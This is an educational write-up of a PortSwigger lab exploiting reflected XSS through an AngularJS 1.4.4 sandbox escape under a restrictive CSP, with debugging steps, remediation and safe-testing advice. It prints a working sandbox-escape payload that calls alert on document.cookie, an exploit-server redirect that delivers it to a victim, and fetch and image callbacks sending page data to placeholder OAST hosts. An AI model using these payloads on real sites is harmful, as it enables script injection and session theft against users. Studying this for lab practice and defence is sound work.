# Reflected XSS with AngularJS Sandbox Escape and CSP                 

## 1. Vulnerability Overview

This PortSwigger Web Security Academy lab demonstrates a Reflected Cross-Site Scripting (XSS) vulnerability involving AngularJS 1.4.4, AngularJS expression evaluation, and an AngularJS sandbox escape technique.

The application reflects the user-controlled `search` parameter into the HTML response without adequately preventing attacker-controlled HTML and AngularJS directives from being interpreted.

The application also loads AngularJS and initializes it using:

```html
<script type="text/javascript" src="/resources/js/angular_1-4-4.js"></script>
<body ng-app ng-csp>
```

The observed Content Security Policy was:

```http
Content-Security-Policy: default-src 'self'; script-src 'self'; style-src 'unsafe-inline' 'self'
```

The vulnerability involves combining:

- Reflected HTML injection.
- AngularJS expression evaluation.
- AngularJS event directives.
- The `$event` object.
- The browser's `composedPath()` method.
- AngularJS's `orderBy` filter.
- An AngularJS sandbox escape technique.

**Vulnerability:** Reflected XSS  
**Framework:** AngularJS 1.4.4  
**Security mechanisms:** CSP and AngularJS sandbox  
**Result:** Successful lab exploitation through the PortSwigger Exploit Server.

---

## 2. Source & Sink Identification

### Source

The vulnerable parameter was:

```text
search
```

Initial test request:

```http
GET /?search=zzXSS12345zz HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
```

The response contained:

```html
<h1>0 search results for 'zzXSS12345zz'</h1>
```

This confirmed that the parameter was reflected in the HTML response.

### Sink

Two processing stages were relevant:

**HTML parsing**

The reflected input was interpreted as HTML, allowing an attacker-controlled element to enter the page.

**AngularJS expression processing**

AngularJS processed the injected `ng-focus` directive and evaluated its associated expression when the corresponding event occurred.

The distinction is important:

- Source: `search` parameter.
- HTML injection: Browser interprets the injected markup.
- AngularJS execution context: AngularJS processes the injected directive.

---

## 3. Practical Investigation: Step by Step

This section documents how the vulnerability was investigated using Caido, Firefox DevTools, and AngularJS source-code inspection.

### Step 1: Intercept the initial request in Caido

First, browse the lab normally while Caido is capturing HTTP traffic.

Find the main page request:

```http
GET /?search=...
```

Send the request to Repeater.

Replace the search value with a unique marker:

```text
zzXSS12345zz
```

Send the request and inspect the response body.

Observed reflection:

```html
<h1>0 search results for 'zzXSS12345zz'</h1>
```

**Why this step matters:**

Before testing XSS, identify exactly where the user-controlled value appears in the response.

Do not assume that every reflected parameter is vulnerable.

### Step 2: Inspect the response headers

In Caido, open the response headers for the main HTML page.

Identify:

```http
Content-Security-Policy: default-src 'self'; script-src 'self'; style-src 'unsafe-inline' 'self'
```

Record this policy because it can influence the exploit strategy.

Also inspect the response body for JavaScript framework references.

### Step 3: Identify AngularJS

In the HTML response, locate:

```html
<script type="text/javascript" src="/resources/js/angular_1-4-4.js"></script>
<body ng-app ng-csp>
```

Important observations:

- `angular_1-4-4.js` identifies AngularJS 1.4.4.
- `ng-app` initializes the AngularJS application.
- `ng-csp` enables AngularJS's CSP-compatible mode.

**Investigation tip:**

Search the HTML response for:

```text
angular
ng-app
ng-csp
```

You do not need to inspect the entire application source code at this stage.

### Step 4: Confirm AngularJS expression evaluation

Return to Caido Repeater.

Test:

```text
{{7*7}}
```

Send the request and inspect the response.

Observed result:

```html
<h1 class="ng-binding">0 search results for '49'</h1>
```

The expression was evaluated and returned `49`.

**Why this test matters:**

It confirms that the reflected input is being processed by AngularJS expression evaluation.

This is more informative than simply finding an AngularJS script file.

### Step 5: Confirm HTML injection

Next, test:

```html
<input id="x">
```

Observed response:

```html
<h1>0 search results for '<input id="x">'</h1>
```

The injected input element appeared in the resulting HTML.

This confirmed that the reflection was not being safely encoded as plain text.

### Step 6: Investigate AngularJS event directives

Next, test:

```html
<input id=x ng-focus=alert(1)>
```

Observed response:

```html
<input id="x" ng-focus="alert(1)">
```

The directive appeared in the reflected HTML.

However, clicking or focusing the element did not produce the expected alert.

**Important lesson:**

Seeing an AngularJS directive in the DOM does not automatically prove that its expression executed.

You must investigate:

1. Whether AngularJS compiled the element.
2. Whether the event listener was registered.
3. Whether the correct event occurred.
4. Whether the expression was evaluated.

### Step 7: Open Firefox DevTools and inspect the element

Open the lab page in Firefox.

Press:

```text
F12
```

Navigate to:

```text
Inspector
```

Find the injected input element in the DOM.

Click the element to select it.

Now open the Console tab.

Firefox exposes the currently selected DOM element through:

```javascript
$0
```

This is useful because `$0` refers to the element currently selected in the Inspector.

Inspect its attributes:

```javascript
$0.id
```

Expected observation:

```text
"x"
```

Then:

```javascript
$0.getAttribute("ng-focus")
```

Expected observation:

```text
"$event.type"
```

This confirmed that the directive attribute was present on the selected DOM element.

### Step 8: Understand the undefined return value

During testing, the following was executed:

```javascript
$0.focus()
```

Console output:

```text
undefined
```

This is normal.

The `focus()` method does not return the event handler's output.

Therefore:

- `undefined` does not prove that the focus event failed.
- It also does not prove that the AngularJS expression executed.

To verify event execution, observe the event callback or inspect the framework's event-handling implementation.

### Step 9: Inspect the CSP error

While testing, Firefox displayed:

```text
Content-Security-Policy: The page’s settings blocked a JavaScript eval (script-src) from being executed because it violates the following directive: “script-src 'self'” (Missing 'unsafe-eval')
```

This was an important observation.

The CSP did not allow dynamic code generation through `eval()` or `new Function()`.

However, the page still loaded AngularJS because the framework script was hosted on the same origin.

This led to investigating AngularJS's CSP-compatible mode.

### Step 10: Inspect AngularJS source code

In Firefox DevTools:

1. Open the **Debugger** tab.
2. Find the loaded file named `angular_1-4-4.js`.
3. Open the source.
4. Use `Ctrl + F` to search for relevant terms.
5. Inspect the surrounding implementation rather than reading the entire minified file.

The following terms were investigated:

```text
orderBy
Bd
$event
```

#### A. Locate orderBy registration

The source contained:

```javascript
a("orderBy", Bd);
```

This revealed that the function `Bd` was registered as the AngularJS `orderBy` filter.

The next step was to locate the implementation:

```javascript
function Bd(b) {
    ...
}
```

The function was minified, so the relevant code was inspected in smaller sections.

#### B. Understand the orderBy implementation

One relevant section:

```javascript
var e = d.get(a);
```

This obtains the value associated with a sorting predicate for an array element.

Another relevant section:

```javascript
b.sort(function(a,b) {
    ...
});
```

This uses JavaScript's native sorting mechanism.

The comparison callback executes while sorting the array.

This is important because the supplied exploit uses the filter to process the event path array and evaluate its sorting expression.

**Investigation tip:**

When a function is minified:

- Search for its registration first.
- Locate the function declaration.
- Inspect the relevant internal calls.
- Use the Pretty Print (`{}`) option if available.
- Avoid spending time reading unrelated utility functions.

### Step 11: Inspect AngularJS event directive implementation

Search the AngularJS source for:

```text
ng-focus
```

The relevant implementation was:

```javascript
m("click dblclick mousedown mouseup mouseover mouseout mousemove mouseenter mouseleave keydown keyup keypress submit focus blur copy cut paste".split(" "), function(a) {
    var c = va("ng-" + a);

    Ic[c] = ["$parse", "$rootScope", function(d,e) {
        return {
            restrict: "A",
            compile: function(f,g) {
                var h = d(g[c], null, !0);

                return function(c,d) {
                    d.on(a, function(d) {
                        var f = function() {
                            h(c, {$event:d});
                        };

                        wg[a] && e.$$phase
                            ? c.$evalAsync(f)
                            : c.$apply(f);
                    });
                };
            }
        };
    }];
});
```

Important observations:

**Event listener registration:**

```javascript
d.on(a, function(d) {
```

AngularJS registers a listener for the corresponding browser event.

**Expression preparation:**

```javascript
var h = d(g[c], null, !0);
```

AngularJS uses `$parse` to prepare the expression.

**Event object injection:**

```javascript
h(c, {$event:d});
```

The browser event object is passed into the expression through `$event`.

This explains why the exploit can access the event object from an AngularJS directive.

---

## 4. Browser Event Investigation: composedPath()

This was another important part of the investigation.

The goal was to understand what `$event.composedPath()` returns and why the event path matters.

### Step 1: Select a DOM element

In Firefox:

1. Open DevTools.
2. Go to Inspector.
3. Select an element inside the page.
4. Open Console.

The selected element can be accessed using:

```javascript
$0
```

### Step 2: Register a click listener

Execute:

```javascript
document.addEventListener("click", e => {
    console.log("Event path:", e.composedPath());
}, true);
```

Console returned:

```text
undefined
```

This was expected because `addEventListener()` does not return the callback's output.

### Step 3: Trigger the event

Click a non-navigating area of the page.

The listener then displayed:

```javascript
Array(6) [
  section.maincontainer,
  div,
  body.ng-scope,
  html,
  HTMLDocument,
  Window
]
```

Important observation:

The event propagation path included `Window`.

This was relevant because the supplied exploit uses the event path as an array processed by AngularJS.

### Step 4: Understand the initial focus test problem

A document-level focus listener was tested:

```javascript
document.addEventListener("focus", e => {
    console.log(e.composedPath());
}, true);
```

The observed output was:

```javascript
Array(2) [
  HTMLDocument,
  Window
]
```

This was not the full path from the intended input element.

The focus event is not normally bubbling, and the listener was attached at the document level in capture mode.

The observed result did not establish the full input focus path.

### Step 5: Select the correct search input

The following was executed in Console:

```javascript
const input =
    document.querySelector('input[type="search"]') ||
    document.querySelector('input');

console.log(input);
```

Observed element:

```html
<input type="text" placeholder="Search the blog..." name="search">
```

The input was successfully identified.

### Step 6: Understand why clicking caused page reloads

The search input belongs to a search form.

During testing, clicking the search button caused navigation and the Console output disappeared.

This created confusion because the page reload destroyed the JavaScript event listener registered in the previous page context.

**Important lesson:**

Do not click the Search button when the goal is only to trigger the input's focus event.

Clicking the input itself is different from submitting the form.

### Step 7: Better way to test focus without submitting the form

After identifying the input, register a listener directly on that element:

```javascript
const input = document.querySelector('input[name="search"]');

input.addEventListener("focus", e => {
    console.log("Target:", e.target);
    console.log("Path:", e.composedPath());
}, { once: true });
```

Then programmatically focus it:

```javascript
input.focus();
```

This avoids clicking the Search button or submitting the form.

The important distinction:

```javascript
input.focus();
```

triggers focus programmatically, whereas:

```javascript
input.click();
```

simulates a click.

They are not interchangeable.

If the listener is registered before calling `focus()`, the callback can print the event path without requiring form submission.

If you need to interact manually, click inside the input rather than clicking the Search button.

### Step 8: Understand the final observation

The investigation successfully demonstrated:

- A click event path can include `Window`.
- `document.activeElement` identifies the currently focused element.
- `addEventListener()` returning `undefined` is normal.
- Clicking a submit button can reload the page and remove previously registered listeners.
- The event path must be tested using the correct event and target.

The input-specific focus path was not successfully captured during the original investigation, so this report does not claim that it was.

---

## 5. CSP Analysis

The relevant lab CSP was:

```http
Content-Security-Policy: default-src 'self'; script-src 'self'; style-src 'unsafe-inline' 'self'
```

### What does script-src 'self' allow?

It allows scripts from the same origin.

For example:

```html
<script src="/resources/js/angular_1-4-4.js"></script>
```

This is a same-origin external script.

However, the policy restricts inline scripts and dynamic code generation.

### Why was AngularJS still evaluating expressions?

AngularJS has its own expression evaluation mechanism.

The `ng-csp` attribute tells AngularJS to use a CSP-compatible evaluation approach.

It does not disable browser CSP.

It does not add `unsafe-eval`.

### A separate response caused confusion

During the investigation, another response was found with:

```http
Content-Type: application/json; charset=utf-8
```

It contained a different, much larger CSP policy involving:

```text
default-src 'none'
nonce
strict-dynamic
```

This was not the relevant HTML lab response.

The important lesson:

**Always inspect the CSP header belonging to the exact HTML response where the vulnerable input is reflected.**

Different endpoints can return different CSP policies.

---

## 6. Proof of Concept (PoC)

### Initial reflection

```text
/?search=zzXSS12345zz
```

Confirmed that the parameter was reflected.

### AngularJS expression evaluation

```text
{{7*7}}
```

Observed:

```text
49
```

### HTML injection

```html
<input id="x">
```

Confirmed that the injected element appeared in the HTML.

### AngularJS directive

```html
<input id=x ng-focus=alert(1)>
```

Confirmed that the directive was reflected.

### Final supplied expression

```html
<input id=x ng-focus="$event.composedPath() | orderBy:'(z=alert)(document.cookie)'">
```

The expression combines:

- Focus event handling.
- Event object access.
- Event path retrieval.
- AngularJS filter processing.
- Function assignment and invocation.

### Exploit Server delivery

The supplied solution used a redirect from the Exploit Server:

```html
<script>
location='https://YOUR-LAB-ID.web-security-academy.net/?search=URL-ENCODED-PAYLOAD#x';
</script>
```

The fragment:

```text
#x
```

matches the injected element:

```html
id=x
```

This allows the browser to navigate to the target element and trigger the focus behavior used by the lab.

The exploit was stored on the PortSwigger Exploit Server and delivered to the victim.

**Result: The lab was successfully solved.**

---

## 7. Payload Breakdown

| Component | Purpose |
|---|---|
| `<input>` | Creates an HTML input element |
| `id=x` | Identifies the injected element |
| `ng-focus` | Registers an AngularJS focus directive |
| `$event` | Provides access to the browser event object |
| `composedPath()` | Returns the event propagation path |
| `\|` | AngularJS filter operator |
| `orderBy` | Processes the event path array |
| `:` | Passes an argument to the filter |
| `(z=alert)` | Assigns the alert function to a variable |
| `(document.cookie)` | Passes the cookie value to the function |
| `#x` | Targets the element with ID `x` |

### Understanding `(z=alert)(document.cookie)`

This can be understood in two operations:

```javascript
z = alert;
z(document.cookie);
```

First, the `alert` function reference is assigned to `z`.

Then the function is called using `z()`.

`z` is not an event handler. It is a variable holding a function reference.

The assignment and invocation are part of the sandbox escape technique.

---

## 8. Real-World Bug Bounty and Pentesting Workflow

The PortSwigger lab uses an older AngularJS version and a specific expression evaluation behavior.

Do not assume the exact exploit will work against every AngularJS application.

The following workflow is more useful for real assessments.

### Phase 1: Identify the framework

Look for:

- AngularJS scripts.
- AngularJS version.
- `ng-app`.
- `ng-csp`.
- AngularJS directives.

Check whether the application actually uses AngularJS 1.x.

### Phase 2: Find attacker-controlled input

Investigate:

- Search parameters.
- URL parameters.
- Hash fragments.
- Form inputs.
- Stored comments.
- Profile fields.
- Other reflected content.

Determine whether the input is inserted as text, HTML, an attribute, or an AngularJS expression.

### Phase 3: Identify the execution context

Determine whether the input reaches:

- HTML parsing.
- AngularJS interpolation.
- An AngularJS directive.
- An event handler.
- A DOM manipulation function.

Do not assume successful HTML injection automatically proves XSS.

### Phase 4: Inspect the framework implementation

If AngularJS is involved, investigate:

- Directive registration.
- `$parse`.
- Event handler implementation.
- Filter registration.
- Expression evaluation.
- Relevant object access restrictions.

Use the actual framework version when inspecting the source.

### Phase 5: Inspect CSP

Inspect the exact vulnerable HTML response.

Look for:

```text
script-src
default-src
unsafe-inline
unsafe-eval
nonce
strict-dynamic
```

Consider whether CSP prevents a particular execution or callback mechanism.

### Phase 6: Validate with harmless execution

Start with a harmless proof of execution.

For example, a controlled `alert()` test can confirm whether the browser executed the expression.

For a blind execution context, use an OAST callback.

### Phase 7: Use Omni OAST or Burp Collaborator

OAST is especially useful when:

- The JavaScript executes in another user's browser.
- The result is not visible in the HTTP response.
- The execution happens later through stored content.
- The vulnerable page is inaccessible to the tester after submission.

#### Example A: Burp Collaborator

1. Open Burp Suite Professional.
2. Open the Collaborator client.
3. Generate a unique Collaborator payload.
4. Copy its HTTP-capable domain.
5. Use a harmless execution test to send `document.domain` to that endpoint.
6. Submit the test through the suspected vulnerable input.
7. Check the Collaborator interactions.

Safe example:

```javascript
fetch(
    'https://YOUR-COLLABORATOR-ID.oastify.com/?domain=' +
    encodeURIComponent(document.domain),
    { mode: 'no-cors' }
);
```

Here:

- `document.domain` identifies the current document's domain.
- `encodeURIComponent()` safely encodes the value for a URL.
- `fetch()` makes an HTTP request to the unique Collaborator endpoint.
- `no-cors` allows a simple cross-origin request without making the response readable by the page.

This is only a harmless domain callback, not a session-cookie collection test.

#### Example B: Omni OAST

1. Open your Omni OAST dashboard.
2. Generate a unique HTTP interaction endpoint.
3. Copy the exact endpoint supplied by Omni.
4. Use the same harmless `document.domain` callback pattern, replacing the placeholder with your generated endpoint.
5. Submit the test input.
6. Check whether Omni records the incoming HTTP interaction.

Generic example:

```javascript
fetch(
    'https://YOUR-UNIQUE-OMNI-HTTP-ENDPOINT/?domain=' +
    encodeURIComponent(document.domain),
    { mode: 'no-cors' }
);
```

Do not invent the endpoint hostname. Always use the exact URL generated by your OAST service.

#### Important: CSP can block callbacks

The example uses `fetch()`, which is controlled by `connect-src`.

If the page has:

```http
connect-src 'self'
```

an external Collaborator or Omni request may be blocked.

Similarly:

- `img-src` controls image-based callbacks.
- `form-action` controls form submissions.
- `default-src` can act as a fallback for certain resource directives.

Therefore, a missing callback does not automatically mean that JavaScript did not execute.

Check the browser Console for CSP errors.

Also remember that CORS and CSP are different:

- CSP controls which outbound connections the page may initiate.
- CORS controls whether JavaScript can read a cross-origin response.

A simple no-cors request may reach an OAST endpoint even though the response is not readable by the page.

#### Example C: Image-based callback alternative

If the page's CSP allows external image requests, another harmless test is:

```javascript
new Image().src =
    'https://YOUR-OAST-ENDPOINT/?domain=' +
    encodeURIComponent(document.domain);
```

This uses an image request rather than `fetch()`.

However, it requires the external endpoint to be permitted by `img-src`.

Do not keep switching callback methods randomly. First inspect the CSP and select a method compatible with the permitted resource directives.

### Phase 8: Record OAST evidence

For a blind XSS or callback-based test, record:

- Vulnerable endpoint.
- Input parameter.
- Unique OAST identifier.
- Callback timestamp.
- HTTP or DNS interaction type.
- Browser-side CSP errors, if any.
- Whether the result was reproducible.

Use a unique marker for every test.

Never treat an unrelated or old OAST interaction as proof of the current vulnerability.

### Phase 9: Assess impact safely

For real bug bounty and pentest assessments:

- Use your own test account.
- Use harmless markers.
- Do not collect real user cookies or credentials.
- Do not access other users' accounts.
- Follow the program's rules of engagement.
- Stop after obtaining sufficient proof.

---

## 9. Common Mistakes and Troubleshooting

| Mistake | Why it happens | Better approach |
|---|---|---|
| Assuming reflection means XSS | Reflection is only the starting point | Identify the exact execution context |
| Assuming a directive executes automatically | Event may never occur | Verify the event trigger |
| Clicking Search while testing focus | Form submission causes navigation | Use `input.focus()` or click the input without submitting |
| Losing Console output | Page reload destroys old listeners | Enable Preserve Log or register the listener after reload |
| Seeing `undefined` and assuming failure | Event registration methods return undefined | Look for the callback output |
| Inspecting the wrong element | `$0` refers to the currently selected Inspector element | Verify `$0` and its attributes |
| Inspecting the wrong CSP | Different endpoints can have different headers | Use the vulnerable HTML response |
| Reading too much minified source | Framework source is large and compressed | Search relevant registrations and implementations |
| Assuming every event path is identical | Event targets and propagation differ | Test the actual event type |
| Assuming missing OAST means no XSS | CSP or network restrictions may block callbacks | Inspect Console and CSP directives |
| Assuming CORS blocks every outbound request | CORS mainly controls response access | Understand the difference between CSP and CORS |

### Useful Firefox DevTools commands

Inspect the selected element:

```javascript
$0
```

Read its ID:

```javascript
$0.id
```

Read its AngularJS directive:

```javascript
$0.getAttribute("ng-focus")
```

Find the search input:

```javascript
document.querySelector('input[name="search"]')
```

Check the currently focused element:

```javascript
document.activeElement
```

Register a focus listener without submitting the form:

```javascript
const input = document.querySelector('input[name="search"]');

input.addEventListener('focus', e => {
    console.log("Target:", e.target);
    console.log("Path:", e.composedPath());
}, { once: true });

input.focus();
```

Remember:

- `document.activeElement` identifies the currently focused element.
- `e.composedPath()` returns the event's propagation path.
- `input.focus()` triggers focus programmatically.
- `input.click()` is not the same as `input.focus()`.

---

## 10. Remediation

### 1. Context-aware output encoding

Do not insert untrusted input directly into HTML.

Use context-appropriate output encoding.

### 2. Avoid unsafe HTML insertion

Avoid assigning untrusted input to `innerHTML`.

Prefer safe text insertion methods such as `textContent`.

### 3. Upgrade AngularJS

AngularJS 1.4.4 is outdated.

Upgrade to a supported framework and avoid relying on obsolete sandbox behavior.

### 4. Do not trust client-side sandboxing

AngularJS expression sandboxing should not be treated as a security boundary.

### 5. Implement a restrictive CSP

Use a carefully designed CSP with:

- Nonce-based script authorization.
- Restricted script sources.
- No unnecessary `unsafe-inline`.
- No unnecessary `unsafe-eval`.

### 6. Protect sensitive cookies

Use appropriate cookie attributes:

```http
Set-Cookie: SessionId=...; Secure; HttpOnly; SameSite=Lax
```

These attributes reduce certain impacts but do not eliminate XSS.

---

## 11. Key Learning Points

1. Reflection alone does not establish XSS.
2. HTML injection and JavaScript execution are different stages.
3. AngularJS directives can provide expression execution contexts.
4. `$event` exposes the browser event object to AngularJS expressions.
5. `composedPath()` returns an event propagation path.
6. AngularJS filters such as `orderBy` can have security implications when combined with unsafe expression evaluation.
7. AngularJS sandboxing is not a reliable security boundary.
8. CSP and AngularJS sandboxing are separate security mechanisms.
9. `ng-csp` does not disable browser CSP.
10. The exact CSP response for the vulnerable HTML page must be inspected.
11. Event triggering is an essential part of event-based XSS testing.
12. DevTools output must be interpreted correctly.
13. OAST is useful for validating blind execution.
14. CSP can prevent outbound OAST callbacks even when some JavaScript execution occurs.
15. Real-world testing requires identifying the source, execution context, trigger, and impact rather than blindly reusing a lab payload.

---

## 12. References

- [PortSwigger Web Security Academy — Cross-site scripting](https://portswigger.net/web-security/cross-site-scripting)
- [AngularJS 1.4.4 Documentation](https://code.angularjs.org/1.4.4/docs/)
- [AngularJS orderBy Filter](https://code.angularjs.org/1.4.4/docs/api/ng/filter/orderBy)
- [MDN — Event.composedPath()](https://developer.mozilla.org/en-US/docs/Web/API/Event/composedPath)
- [MDN — Content Security Policy](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CSP)
- [OWASP Cross Site Scripting Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
- [Burp Collaborator Documentation](https://portswigger.net/burp/documentation/collaborator)
- [OWASP Cross-Site Scripting Testing Guide](https://owasp.org/www-project-web-security-testing-guide/)
